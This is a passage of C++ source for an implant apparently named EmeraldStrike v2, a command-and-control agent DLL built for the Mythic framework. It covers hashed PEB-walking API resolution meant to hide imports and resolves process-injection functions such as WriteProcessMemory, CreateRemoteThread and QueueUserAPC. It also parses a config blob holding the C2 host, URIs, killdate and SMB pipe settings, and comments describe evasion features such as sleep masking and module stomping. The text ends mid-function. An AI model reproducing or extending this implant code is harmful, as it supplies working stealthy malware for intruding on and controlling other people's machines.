// EmeraldStrike v2 — src/core/main.cc (W2: DllMain + config + agent_main loop)
//
// Ported from docs/specs-v2/v1-reference/src/main.cc (v1-final), restructured
// for the v2 tree:
//   * utility layer (es_malloc/es_memcpy/... + AES/HMAC/mythic_encrypt) is
//     W1's core/{utils,crypto}.cc — only the main.cc-local helpers
//     (base64, UUID wrap, send path, TLV packing) stayed here, matching v1.
//   * transport is W3's src/transport/http.cc (transport_http.h).
//   * P1a trims vs v1 (see bottom-of-file decision list): no guardrails, no
//     module stomp/shift, no sleepmask/beacon-gate, no TRACE file-append, no
//     x86 branches, no azure_blob, no socks/rpfwd, no delegate relay (P1b).
//
// Wire format is frozen by docs/specs-v2/wire-contract.md — it wins disputes.

#include "config.h"
#include "common.h"
#include "salt.h"
#include "tlv.h"
#include "parser.h"
#include "package.h"
#include "commands.h"
#include "evasion/guardrails.h"
#include "crypto.h"

#ifdef HTTP_TRANSPORT
#include "transport_http.h"   // W3: http_post_response
#endif

#ifdef AZURE_BLOB_TRANSPORT
#include "transport_azure_blob.h"   // P4-F: blob_post_response
// The send path in this file only knows http_post_response; under the blob
// transport the same call goes through the ats/sta REST relay. Defined after
// the include so the header's real prototype stays visible to readers.
#define http_post_response blob_post_response
#endif

// W-D2: rportfwd relay data plane (only compiled when rportfwd selected)
#ifdef INCLUDE_RPFWD
#include "rpfwd.h"
#endif

// transport_smb.h declares the ALWAYS-COMPILED client half too (link/
// relay from any transport); the server-half functions are only CALLED
// under SMB_TRANSPORT, so an unconditional include is link-safe.
#include "transport_smb.h"

// ─── Dispatch contract (v1 commands.h carried this; the v2 header set only
// carries handler prototypes, so the entry points are declared here and
// defined in core/dispatch.cc) ───
VOID register_commands(PINSTANCE inst);
VOID dispatch_command(PINSTANCE inst, const char* cmd_name, BYTE* args, DWORD args_len,
                      BYTE** out_data, DWORD* out_len, BOOL* out_error);

// Delegate relay-frame magic prefix (blueprint smb-p2p-delegate-flow.md;
// smb.cc — B1 — carries its own identical define). Frames the parent sends
// over a linked peer's pipe start with 0xFF to distinguish relay traffic.
#define DELEGATE_RELAY_MAGIC 0xFF

// Jittered alertable idle — core/sleep.cc (P1a spec hard constraint #5:
// SleepEx(interval + jitter, TRUE)). No v2 header declares it (headers are
// frozen), so the prototype lives here.
VOID do_sleep(PINSTANCE inst, DWORD ms);

// ─── Compiler-generated intrinsics for -nostdlib builds ───
extern "C" void* memset(void* dst, int val, size_t len) {
    BYTE* d = (BYTE*)dst;
    for (size_t i = 0; i < len; i++) d[i] = (BYTE)val;
    return dst;
}

extern "C" void* memcpy(void* dst, const void* src, size_t len) {
    BYTE* d = (BYTE*)dst;
    const BYTE* s = (const BYTE*)src;
    for (size_t i = 0; i < len; i++) d[i] = s[i];
    return dst;
}

#ifdef __x86_64__
// ___chkstk_ms: clang's prologue pairs this with `sub rsp, rax` and RAX
// must hold the frame size on return. The no-op satisfies that contract
// (RAX untouched). The OS faults stack pages in on demand for naturally
// growing frames; a >4KB frame could jump the guard page, but no agent
// function reaches that today (largest frames are ~2KB) - revisit with a
// real probe if a big-frame function is ever added. A previous raw-asm
// probe version broke the whole TU: file-scope __asm__ blocks with numeric
// local labels interact badly with the -masm=intel code stream here
// (proven live: harness path died at the first checkin send).
extern "C" void ___chkstk_ms(void) {
}
#endif

// ─── Globals ───
// DLL mode: static INSTANCE with standard global access. common.h's
// EMERALDSTRIKE_INSTANCE macro resolves to &g_Instance.
INSTANCE g_Instance;
static BOOL g_Initialized = FALSE;

EXTERN_C PVOID _get_instance(VOID) {
    return (PVOID)&g_Instance;
}

// Force .reloc section retention — reflective loaders crash without it.
EXTERN_C __attribute__((used)) PVOID _es_reloc_anchor = (PVOID)&_get_instance;

// ─── Base64 encode/decode (table-less) ───
// v1 kept these in main.cc (with extern declarations at call sites in
// smb.cc/cmd_link.cc); v2 keeps the same ownership so W4 command files
// (upload/download) extern-declare against these exact symbols.

static char b64_enc_char(int idx) {
    if (idx < 26) return 'A' + idx;
    if (idx < 52) return 'a' + (idx - 26);
    if (idx < 62) return '0' + (idx - 52);
    if (idx == 62) return '+';
    return '/';
}

static int b64_dec_char(BYTE c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
}

BYTE* base64_encode(PINSTANCE inst, const BYTE* input, DWORD input_len, DWORD* out_len) {
    DWORD enc_len = ((input_len + 2) / 3) * 4;
    BYTE* output = (BYTE*)es_malloc(inst, enc_len + 1);
    if (!output) return NULL;

    DWORD j = 0;
    for (DWORD i = 0; i < input_len; i += 3) {
        DWORD rem = input_len - i;
        BYTE a = input[i];
        BYTE b = rem > 1 ? input[i + 1] : 0;
        BYTE c = rem > 2 ? input[i + 2] : 0;

        output[j++] = b64_enc_char(a >> 2);
        output[j++] = b64_enc_char(((a & 0x03) << 4) | (b >> 4));
        output[j++] = rem > 1 ? b64_enc_char(((b & 0x0F) << 2) | (c >> 6)) : '=';
        output[j++] = rem > 2 ? b64_enc_char(c & 0x3F) : '=';
    }

    output[j] = 0;
    *out_len = j;
    return output;
}

BYTE* base64_decode(PINSTANCE inst, const BYTE* input, DWORD input_len, DWORD* out_len) {
    while (input_len > 0 && (input[input_len - 1] == '\n' || input[input_len - 1] == '\r' || input[input_len - 1] == ' '))
        input_len--;
    if (input_len == 0 || input_len % 4 != 0) return NULL;

    DWORD dec_len = (input_len / 4) * 3;
    if (input[input_len - 1] == '=') dec_len--;
    if (input[input_len - 2] == '=') dec_len--;

    BYTE* output = (BYTE*)es_malloc(inst, dec_len + 1);
    if (!output) return NULL;

    DWORD j = 0;
    for (DWORD i = 0; i < input_len; i += 4) {
        int va = b64_dec_char(input[i]);
        int vb = b64_dec_char(input[i + 1]);
        int vc = (input[i + 2] == '=') ? 0 : b64_dec_char(input[i + 2]);
        int vd = (input[i + 3] == '=') ? 0 : b64_dec_char(input[i + 3]);

        if (va < 0 || vb < 0 || vc < 0 || vd < 0) {
            es_free(inst, output);
            return NULL;
        }

        DWORD triple = ((DWORD)va << 18) | ((DWORD)vb << 12) | ((DWORD)vc << 6) | (DWORD)vd;

        if (j < dec_len) output[j++] = (triple >> 16) & 0xFF;
        if (j < dec_len) output[j++] = (triple >> 8) & 0xFF;
        if (j < dec_len) output[j++] = triple & 0xFF;
    }

    *out_len = dec_len;
    return output;
}

// ─── DJB2 hashing for PEB module/function resolution ───
DWORD hash_string_djb2(const char* str) {
    DWORD hash = H_MAGIC_KEY;
    int c;
    while ((c = *str++))
        hash = ((hash << H_MAGIC_SEED) + hash) + c;
    return hash;
}

DWORD hash_string_djb2_w(const wchar_t* str) {
    DWORD hash = H_MAGIC_KEY;
    int c;
    while ((c = (char)*str++)) {
        if (c >= 'A' && c <= 'Z') c += 0x20;
        hash = ((hash << H_MAGIC_SEED) + hash) + c;
    }
    return hash;
}

// ─── PEB walking to resolve loaded modules ───
PVOID resolve_module_peb(DWORD hash) {
    PPEB_FULL peb = (PPEB_FULL)__readgsqword(0x60);
    PPEB_LDR_DATA_FULL ldr = peb->Ldr;
    PLIST_ENTRY head = &ldr->InMemoryOrderModuleList;
    PLIST_ENTRY entry = head->Flink;

    while (entry != head) {
        PLDR_DATA_TABLE_ENTRY_FULL mod = CONTAINING_RECORD(entry, LDR_DATA_TABLE_ENTRY_FULL, InMemoryOrderLinks);
        if (mod->BaseDllName.Buffer) {
            DWORD mod_hash = hash_string_djb2_w(mod->BaseDllName.Buffer);
            if (mod_hash == hash)
                return mod->DllBase;
        }
        entry = entry->Flink;
    }
    return NULL;
}

static PVOID resolve_forwarded_module(const char* mod_name) {
    PPEB_FULL peb = (PPEB_FULL)__readgsqword(0x60);
    PPEB_LDR_DATA_FULL ldr = peb->Ldr;
    PLIST_ENTRY head = &ldr->InMemoryOrderModuleList;
    PLIST_ENTRY entry = head->Flink;

    while (entry != head) {
        PLDR_DATA_TABLE_ENTRY_FULL mod = CONTAINING_RECORD(entry, LDR_DATA_TABLE_ENTRY_FULL, InMemoryOrderLinks);
        if (mod->BaseDllName.Buffer) {
            const wchar_t* dll = mod->BaseDllName.Buffer;
            const char* cmp = mod_name;
            int j = 0;
            BOOL match = TRUE;
            while (cmp[j]) {
                char dc = (char)dll[j];
                char sc = cmp[j];
                if (dc >= 'A' && dc <= 'Z') dc += 0x20;
                if (sc >= 'A' && sc <= 'Z') sc += 0x20;
                if (dc != sc) { match = FALSE; break; }
                j++;
            }
            if (match && (dll[j] == L'.' || dll[j] == 0))
                return mod->DllBase;
        }
        entry = entry->Flink;
    }
    return NULL;
}

PVOID resolve_function(PVOID module, DWORD hash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)module;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)module + dos->e_lfanew);
    DWORD export_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD export_size = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (!export_rva) return NULL;

    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)module + export_rva);
    PDWORD names = (PDWORD)((PBYTE)module + exp->AddressOfNames);
    PWORD ordinals = (PWORD)((PBYTE)module + exp->AddressOfNameOrdinals);
    PDWORD functions = (PDWORD)((PBYTE)module + exp->AddressOfFunctions);

    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char* name = (const char*)((PBYTE)module + names[i]);
        if (hash_string_djb2(name) == hash) {
            DWORD func_rva = functions[ordinals[i]];
            if (func_rva >= export_rva && func_rva < export_rva + export_size) {
                const char* fwd = (const char*)((PBYTE)module + func_rva);
                char fwd_mod[64] = {0};
                int dot = 0;
                while (fwd[dot] && fwd[dot] != '.' && dot < 63) {
                    fwd_mod[dot] = fwd[dot];
                    dot++;
                }
                fwd_mod[dot] = 0;
                const char* fwd_func = &fwd[dot + 1];
                PVOID target = resolve_forwarded_module(fwd_mod);
                if (target)
                    return resolve_function(target, hash_string_djb2(fwd_func));
                return NULL;
            }
            return (PVOID)((PBYTE)module + func_rva);
        }
    }
    return NULL;
}


// ─── Resolve all Win32 APIs from PEB ───



VOID resolve_apis(PINSTANCE inst) {
    inst->Modules.Kernel32 = resolve_module_peb(H_MODULE_KERNEL32);
    inst->Modules.Ntdll    = resolve_module_peb(H_MODULE_NTDLL);

    PVOID k32 = inst->Modules.Kernel32;

    inst->Win32.LoadLibraryA    = (fnLoadLibraryA)resolve_function(k32, H_LOADLIBRARYA);
    inst->Win32.GetProcAddress  = (fnGetProcAddress)resolve_function(k32, H_GETPROCADDRESS);
    inst->Win32.VirtualAlloc    = (fnVirtualAlloc)resolve_function(k32, H_VIRTUALALLOC);
    inst->Win32.VirtualProtect  = (fnVirtualProtect)resolve_function(k32, H_VIRTUALPROTECT);
    inst->Win32.VirtualFree     = (fnVirtualFree)resolve_function(k32, H_VIRTUALFREE);
    inst->Win32.CreateThread    = (fnCreateThread)resolve_function(k32, H_CREATETHREAD);
    inst->Win32.WaitForSingleObject = (fnWaitForSingleObject)resolve_function(k32, H_WAITFORSINGLEOBJECT);
    inst->Win32.CloseHandle     = (fnCloseHandle)resolve_function(k32, H_CLOSEHANDLE);
    inst->Win32.Sleep           = (fnSleep)resolve_function(k32, H_SLEEP);
    inst->Win32.ExitProcess     = (fnExitProcess)resolve_function(k32, H_EXITPROCESS);
    inst->Win32.ExitThread      = (fnExitThread)resolve_function(k32, H_EXITTHREAD);
    inst->Win32.GetLastError    = (fnGetLastError)resolve_function(k32, H_GETLASTERROR);
    inst->Win32.GetProcessHeap  = (fnGetProcessHeap)resolve_function(k32, H_GETPROCESSHEAP);
    inst->Win32.HeapAlloc       = (fnHeapAlloc)resolve_function(k32, H_HEAPALLOC);
    inst->Win32.HeapReAlloc     = (fnHeapReAlloc)resolve_function(k32, H_HEAPREALLOC);
    inst->Win32.HeapFree        = (fnHeapFree)resolve_function(k32, H_HEAPFREE);
    inst->Win32.MultiByteToWideChar = (fnMultiByteToWideChar)resolve_function(k32, H_MULTIBYTETOWIDECHAR);

    // File/process APIs
    inst->Win32.CreateFileA          = (fnCreateFileA)resolve_function(k32, H_CREATEFILEA);
    inst->Win32.WriteFile            = (fnWriteFile)resolve_function(k32, H_WRITEFILE);
    inst->Win32.ReadFile             = (fnReadFile)resolve_function(k32, H_READFILE);
    inst->Win32.FindFirstFileA       = (fnFindFirstFileA)resolve_function(k32, H_FINDFIRSTFILEA);
    inst->Win32.FindNextFileA       = (fnFindNextFileA)resolve_function(k32, H_FINDNEXTFILEA);
    inst->Win32.FindClose            = (fnFindClose)resolve_function(k32, H_FINDCLOSE);
    inst->Win32.GetCurrentDirectoryA = (fnGetCurrentDirectoryA)resolve_function(k32, H_GETCURRENTDIRECTORYA);
    inst->Win32.SetCurrentDirectoryA = (fnSetCurrentDirectoryA)resolve_function(k32, H_SETCURRENTDIRECTORYA);
    inst->Win32.CopyFileA            = (fnCopyFileA)resolve_function(k32, H_COPYFILEA);
    inst->Win32.MoveFileA            = (fnMoveFileA)resolve_function(k32, H_MOVEFILEA);
    inst->Win32.DeleteFileA          = (fnDeleteFileA)resolve_function(k32, H_DELETEFILEA);
    inst->Win32.CreateDirectoryA    = (fnCreateDirectoryA)resolve_function(k32, H_CREATEDIRECTORYA);
    inst->Win32.RemoveDirectoryA    = (fnRemoveDirectoryA)resolve_function(k32, H_REMOVEDIRECTORYA);
    inst->Win32.GetFileSize          = (fnGetFileSize)resolve_function(k32, H_GETFILESIZE);
    inst->Win32.GetFileAttributesA   = (fnGetFileAttributesA)resolve_function(k32, H_GETFILEATTRIBUTESA);
    inst->Win32.GetCurrentProcess    = (fnGetCurrentProcess)resolve_function(k32, H_GETCURRENTPROCESS);
    inst->Win32.GetCurrentProcessId  = (fnGetCurrentProcessId)resolve_function(k32, H_GETCURRENTPROCESSID);
    inst->Win32.CreateProcessA       = (fnCreateProcessA)resolve_function(k32, H_CREATEPROCESSA);
    inst->Win32.TerminateProcess     = (fnTerminateProcess)resolve_function(k32, H_TERMINATEPROCESS);
    inst->Win32.OpenProcess          = (fnOpenProcess)resolve_function(k32, H_OPENPROCESS);
    inst->Win32.WriteProcessMemory   = (fnWriteProcessMemory)resolve_function(k32, H_WRITEPROCESSMEMORY);
    inst->Win32.VirtualAllocEx       = (fnVirtualAllocEx)resolve_function(k32, H_VIRTUALALLOCEX);
    // P2 W3 gate caught a latent trap: table fields declared in common.h
    // but never assigned here stay NULL and any command calling them dies
    // with a NULL-call fault (migrate died at VirtualProtectEx, proven
    // live via VEH). Assign the full kernel32-resolvable set; the WinHttp
    // block stays for the P4 winhttp transport (module not loaded yet).
    inst->Win32.VirtualProtectEx     = (fnVirtualProtectEx)resolve_function(k32, H_VIRTUALPROTECTEX);
    inst->Win32.CreateRemoteThread   = (fnCreateRemoteThread)resolve_function(k32, H_CREATEREMOTETHREAD);
    inst->Win32.GetThreadContext     = (fnGetThreadContext)resolve_function(k32, H_GETTHREADCONTEXT);
    inst->Win32.SetThreadContext     = (fnSetThreadContext)resolve_function(k32, H_SETTHREADCONTEXT);
    inst->Win32.OpenThread           = (fnOpenThread)resolve_function(k32, H_OPENTHREAD);
    inst->Win32.CreateFileMappingA   = (fnCreateFileMappingA)resolve_function(k32, H_CREATEFILEMAPPINGA);
    inst->Win32.MapViewOfFile        = (fnMapViewOfFile)resolve_function(k32, H_MAPVIEWOFFILE);
    inst->Win32.UnmapViewOfFile      = (fnUnmapViewOfFile)resolve_function(k32, H_UNMAPVIEWOFFILE);
    inst->Win32.VirtualQuery         = (fnVirtualQuery)resolve_function(k32, H_VIRTUALQUERY);
    inst->Win32.DuplicateHandle      = (fnDuplicateHandle)resolve_function(k32, H_DUPLICATEHANDLE);
    inst->Win32.ReadProcessMemory    = (fnReadProcessMemory)resolve_function(k32, H_READPROCESSMEMORY);
    inst->Win32.VirtualFreeEx        = (fnVirtualFreeEx)resolve_function(k32, H_VIRTUALFREEEX);
    inst->Win32.VirtualQueryEx       = (fnVirtualQueryEx)resolve_function(k32, H_VIRTUALQUERYEX);
    inst->Win32.GetFileAttributesW   = (fnGetFileAttributesW)resolve_function(k32, H_GETFILEATTRIBUTESW);
    inst->Win32.QueueUserAPC         = (fnQueueUserAPC)resolve_function(k32, H_QUEUEUSERAPC);
    inst->Win32.ResumeThread         = (fnResumeThread)resolve_function(k32, H_RESUMETHREAD);
    inst->Win32.CreateProcessW       = (fnCreateProcessW)resolve_function(k32, H_CREATEPROCESSW);

    // Ntdll
    PVOID ntdll = inst->Modules.Ntdll;
    inst->Win32.NtCreateThreadEx     = (fnNtCreateThreadEx)resolve_function(ntdll, H_NTCREATETHREADEX);
    inst->Win32.NtCreateSection      = (fnNtCreateSection)resolve_function(ntdll, H_NTCREATESECTION);
    inst->Win32.NtMapViewOfSection   = (fnNtMapViewOfSection)resolve_function(ntdll, H_NTMAPVIEWOFSECTION);
    inst->Win32.NtUnmapViewOfSection = (fnNtUnmapViewOfSection)resolve_function(ntdll, H_NTUNMAPVIEWOFSECTION);

    // Snapshot (ps command)
    inst->Win32.CreateToolhelp32Snapshot = (fnCreateToolhelp32Snapshot)resolve_function(k32, H_CREATETOOLHELP32SNAPSHOT);
    inst->Win32.Process32First           = (fnProcess32First)resolve_function(k32, H_PROCESS32FIRST);
    inst->Win32.Process32Next            = (fnProcess32Next)resolve_function(k32, H_PROCESS32NEXT);

    // String/host info (checkin message)
    inst->Win32.lstrlenA           = (fnlstrlenA)resolve_function(k32, H_LSTRLENA);
    inst->Win32.lstrcpyA           = (fnlstrcpyA)resolve_function(k32, H_LSTRCPYA);
    inst->Win32.lstrcmpA           = (fnlstrcmpA)resolve_function(k32, H_LSTRCMPA);
    inst->Win32.GetModuleFileNameA = (fnGetModuleFileNameA)resolve_function(k32, H_GETMODULEFILENAMEA);
    inst->Win32.GetComputerNameExA = (fnGetComputerNameExA)resolve_function(k32, H_GETCOMPUTERNAMEXA);
    inst->Win32.GetSystemInfo      = (fnGetSystemInfo)resolve_function(k32, H_GETSYSTEMINFO);
    inst->Win32.GetNativeSystemInfo = (fnGetNativeSystemInfo)resolve_function(k32, H_GETNATIVESYSTEMINFO);
    inst->Win32.OutputDebugStringA = (fnOutputDebugStringA)resolve_function(k32, H_OUTPUTDEBUGSTRINGA);

    // SMB named-pipe APIs (P1b transport; resolved unconditionally, tiny cost)
    inst->Win32.CreateNamedPipeA    = (fnCreateNamedPipeA)resolve_function(k32, H_CREATENAMEDPIPEA);
    inst->Win32.ConnectNamedPipe    = (fnConnectNamedPipe)resolve_function(k32, H_CONNECTNAMEDPIPE);
    inst->Win32.DisconnectNamedPipe = (fnDisconnectNamedPipe)resolve_function(k32, H_DISCONNECTNAMEDPIPE);
    inst->Win32.PeekNamedPipe       = (fnPeekNamedPipe)resolve_function(k32, H_PEEKNAMEDPIPE);

    // Advapi32 (token APIs for the checkin username)
    STK_ADVAPI32(_advapi32);
    inst->Modules.Advapi32 = inst->Win32.LoadLibraryA(_advapi32);
    if (inst->Modules.Advapi32) {
        inst->Win32.OpenProcessToken    = (fnOpenProcessToken)resolve_function(inst->Modules.Advapi32, H_OPENPROCESSTOKEN);
        inst->Win32.GetTokenInformation = (fnGetTokenInformation)resolve_function(inst->Modules.Advapi32, H_GETTOKENINFORMATION);
        inst->Win32.LookupAccountSidA   = (fnLookupAccountSidA)resolve_function(inst->Modules.Advapi32, H_LOOKUPACCOUNTSIDA);
    }

#if defined(HTTP_TRANSPORT) || defined(AZURE_BLOB_TRANSPORT)
    STK_WININET(_wininet);
    inst->Modules.Wininet = inst->Win32.LoadLibraryA(_wininet);
    if (inst->Modules.Wininet) {
        inst->Win32.InternetOpenA       = (fnInternetOpenA)resolve_function(inst->Modules.Wininet, H_INTERNETOPENA);
        inst->Win32.InternetConnectA    = (fnInternetConnectA)resolve_function(inst->Modules.Wininet, H_INTERNETCONNECTA);
        inst->Win32.HttpOpenRequestA    = (fnHttpOpenRequestA)resolve_function(inst->Modules.Wininet, H_HTTPOPENREQUESTA);
        inst->Win32.HttpSendRequestA    = (fnHttpSendRequestA)resolve_function(inst->Modules.Wininet, H_HTTPSENDREQUESTA);
        inst->Win32.HttpQueryInfoA      = (fnHttpQueryInfoA)resolve_function(inst->Modules.Wininet, H_HTTPQUERYINFOA);
        inst->Win32.InternetReadFile    = (fnInternetReadFile)resolve_function(inst->Modules.Wininet, H_INTERNETREADFILE);
        inst->Win32.InternetCloseHandle = (fnInternetCloseHandle)resolve_function(inst->Modules.Wininet, H_INTERNETCLOSEHANDLE);
        inst->Win32.InternetSetOptionA  = (fnInternetSetOptionA)resolve_function(inst->Modules.Wininet, H_INTERNETSETOPTIONA);
    }
#endif

#if defined(AZURE_BLOB_TRANSPORT) && defined(USE_WINHTTP)
    // P4-F: the blob transport's WinHTTP branch needs the winhttp.dll set
    // resolved (the HTTP transport only needs it for the winhttp library
    // choice, which is stamped USE_WINHTTP the same way).
    STK_WINHTTP(_winhttp);
    inst->Modules.Winhttp = inst->Win32.LoadLibraryA(_winhttp);
    if (inst->Modules.Winhttp) {
        inst->Win32.WinHttpOpen               = (fnWinHttpOpen)resolve_function(inst->Modules.Winhttp, H_WINHTTPOPEN);
        inst->Win32.WinHttpConnect            = (fnWinHttpConnect)resolve_function(inst->Modules.Winhttp, H_WINHTTPCONNECT);
        inst->Win32.WinHttpOpenRequest        = (fnWinHttpOpenRequest)resolve_function(inst->Modules.Winhttp, H_WINHTTPOPENREQUEST);
        inst->Win32.WinHttpSendRequest        = (fnWinHttpSendRequest)resolve_function(inst->Modules.Winhttp, H_WINHTTPSENDREQUEST);
        inst->Win32.WinHttpReceiveResponse    = (fnWinHttpReceiveResponse)resolve_function(inst->Modules.Winhttp, H_WINHTTPRECEIVERESPONSE);
        inst->Win32.WinHttpQueryDataAvailable = (fnWinHttpQueryDataAvailable)resolve_function(inst->Modules.Winhttp, H_WINHTTPQUERYDATAAVAILABLE);
        inst->Win32.WinHttpReadData           = (fnWinHttpReadData)resolve_function(inst->Modules.Winhttp, H_WINHTTPREADDATA);
        inst->Win32.WinHttpCloseHandle        = (fnWinHttpCloseHandle)resolve_function(inst->Modules.Winhttp, H_WINHTTPCLOSEHANDLE);
        inst->Win32.WinHttpSetOption          = (fnWinHttpSetOption)resolve_function(inst->Modules.Winhttp, H_WINHTTPSETOPTION);
        inst->Win32.WinHttpAddRequestHeaders  = (fnWinHttpAddRequestHeaders)resolve_function(inst->Modules.Winhttp, H_WINHTTPADDREQUESTHEADERS);
    }
#endif
}

// ─── Config parsing ───
// v1 blob layout (P1a spec 'Config blob layout', byte-exact; all ints BE,
// strings BE-u32 length-prefixed raw bytes, no NUL):
//   [0:36] uuid NUL-padded | [36:68] aes_key 32B | [68:72] interval ms |
//   [72:76] jitter % | [76:80] killdate YYYYMMDD | [80:84] pre_sleep sec |
//   http tail: host str, port u32, ssl u8, user_agent str, get_uri str,
//   post_uri str, query_param str, proxy_flag u8, [proxy fields] |
//   smb tail: pipename str.
VOID parse_config(PINSTANCE inst, const BYTE* buf, DWORD len) {
    DWORD pos = 0;

    // UUID (36 bytes, NUL-padded)
    if (pos + 36 > len) return;
    es_memcpy(inst->Config.uuid, (PVOID)(buf + pos), 36);
    inst->Config.uuid[36] = 0;
    pos += 36;

    // AES key (32 bytes; zero = mythic_encrypts at profile layer)
    if (pos + 32 > len) return;
    es_memcpy(inst->Config.aes_key, (PVOID)(buf + pos), 32);
    pos += 32;

    // Sleep interval (4 bytes, big-endian)
    if (pos + 4 > len) return;
    inst->Config.sleep_ms = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;

    // Jitter (4 bytes, big-endian)
    if (pos + 4 > len) return;
    inst->Config.jitter = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;

    // Killdate (4 bytes, big-endian; YYYYMMDD, 0 = none)
    if (pos + 4 > len) return;
    inst->Config.killdate = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;

    // Pre-sleep seconds (4 bytes, big-endian) — guardrails delay. P1a
    // parses but does not consume it (guardrails is a P2 item); keep the
    // field so the v1 builder blob layout stays byte-exact.
    if (pos + 4 > len) return;
    inst->Config.pre_sleep_seconds = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;

#ifdef HTTP_TRANSPORT
    // Host (length-prefixed string)
    if (pos + 4 > len) return;
    DWORD slen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + slen > len) return;
    DWORD copylen = slen < sizeof(inst->Http.host)-1 ? slen : sizeof(inst->Http.host)-1;
    es_memcpy(inst->Http.host, (PVOID)(buf + pos), copylen);
    inst->Http.host[copylen] = 0;
    pos += slen;

    // Port
    if (pos + 4 > len) return;
    inst->Http.port = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;

    // SSL
    if (pos + 1 > len) return;
    inst->Http.use_ssl = buf[pos++];

    // User-Agent
    if (pos + 4 > len) return;
    slen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + slen > len) return;
    copylen = slen < sizeof(inst->Http.user_agent)-1 ? slen : sizeof(inst->Http.user_agent)-1;
    es_memcpy(inst->Http.user_agent, (PVOID)(buf + pos), copylen);
    inst->Http.user_agent[copylen] = 0;
    pos += slen;

    // GET URI
    if (pos + 4 > len) return;
    slen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + slen > len) return;
    copylen = slen < sizeof(inst->Http.get_uri)-1 ? slen : sizeof(inst->Http.get_uri)-1;
    es_memcpy(inst->Http.get_uri, (PVOID)(buf + pos), copylen);
    inst->Http.get_uri[copylen] = 0;
    pos += slen;

    // POST URI
    if (pos + 4 > len) return;
    slen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + slen > len) return;
    copylen = slen < sizeof(inst->Http.post_uri)-1 ? slen : sizeof(inst->Http.post_uri)-1;
    es_memcpy(inst->Http.post_uri, (PVOID)(buf + pos), copylen);
    inst->Http.post_uri[copylen] = 0;
    pos += slen;

    // Query param
    if (pos + 4 > len) return;
    slen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + slen > len) return;
    copylen = slen < sizeof(inst->Http.query_param)-1 ? slen : sizeof(inst->Http.query_param)-1;
    es_memcpy(inst->Http.query_param, (PVOID)(buf + pos), copylen);
    inst->Http.query_param[copylen] = 0;
    pos += slen;

    // Proxy
    if (pos + 1 > len) return;
    inst->Http.use_proxy = buf[pos++];
    if (inst->Http.use_proxy) {
        // proxy_host
        if (pos + 4 > len) return;
        slen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
        pos += 4;
        if (pos + slen > len) return;
        copylen = slen < sizeof(inst->Http.proxy_host)-1 ? slen : sizeof(inst->Http.proxy_host)-1;
        es_memcpy(inst->Http.proxy_host, (PVOID)(buf + pos), copylen);
        inst->Http.proxy_host[copylen] = 0;
        pos += slen;

        // proxy_port
        if (pos + 4 > len) return;
        inst->Http.proxy_port = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
        pos += 4;

        // proxy_user
        if (pos + 4 > len) return;
        slen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
        pos += 4;
        if (pos + slen > len) return;
        copylen = slen < sizeof(inst->Http.proxy_user)-1 ? slen : sizeof(inst->Http.proxy_user)-1;
        es_memcpy(inst->Http.proxy_user, (PVOID)(buf + pos), copylen);
        inst->Http.proxy_user[copylen] = 0;
        pos += slen;

        // proxy_pass
        if (pos + 4 > len) return;
        slen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
        pos += 4;
        if (pos + slen > len) return;
        copylen = slen < sizeof(inst->Http.proxy_pass)-1 ? slen : sizeof(inst->Http.proxy_pass)-1;
        es_memcpy(inst->Http.proxy_pass, (PVOID)(buf + pos), copylen);
        inst->Http.proxy_pass[copylen] = 0;
        pos += slen;
    }
#endif

#ifdef SMB_TRANSPORT
    // NB: v1 re-declared slen/copylen here, which collides with the HTTP
    // tail's function-scope locals when the builder stamps BOTH transports
    // (C2 profiles are ["http","smb"]). Distinct names keep dual-transport
    // builds compiling; the wire layout is unchanged.
    if (pos + 4 > len) return;
    DWORD smb_len = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + smb_len > len) return;
    DWORD smb_copy = smb_len < sizeof(inst->Smb.pipename)-1 ? smb_len : sizeof(inst->Smb.pipename)-1;
    es_memcpy(inst->Smb.pipename, (PVOID)(buf + pos), smb_copy);
    inst->Smb.pipename[smb_copy] = 0;
    pos += smb_len;
#endif

#ifdef AZURE_BLOB_TRANSPORT
    // P4-F blob tail: endpoint, container, sas — packed by esbuild.config_bytes
    // in exactly this order. Distinct locals (bslen/bcopy) so an azure-only
    // build (no HTTP/SMB tail) still compiles.
    DWORD bslen, bcopy;

    // Endpoint host ({account}.blob.core.windows.net)
    if (pos + 4 > len) return;
